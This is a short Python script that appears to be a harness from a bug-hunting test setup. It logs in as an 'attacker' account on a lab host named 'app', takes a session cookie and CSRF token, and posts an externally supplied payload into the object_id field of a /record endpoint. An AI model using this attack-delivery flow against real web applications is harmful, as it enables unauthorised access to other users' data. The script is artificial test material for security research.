import http.client
import os
from http.cookies import SimpleCookie
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
username = os.environ["BUGHUNTER_ATTACKER_USERNAME"]
password = os.environ["BUGHUNTER_ATTACKER_PASSWORD"]
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/login", body=urlencode({"username": username, "password": password}), headers={"Content-Type": "application/x-www-form-urlencoded"})
login = connection.getresponse()
login.read()
sid = SimpleCookie(login.getheader("Set-Cookie"))["sid"].value
connection.request("GET", "/whoami", headers={"Cookie": "sid=" + sid})
identity = connection.getresponse()
csrf = identity.read().decode("utf-8").splitlines()[1]
connection.request("POST", "/record", body=urlencode({"object_id": payload, "csrf": csrf}), headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "sid=" + sid})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.request("GET", "/health")
connection.getresponse().read()
connection.close()
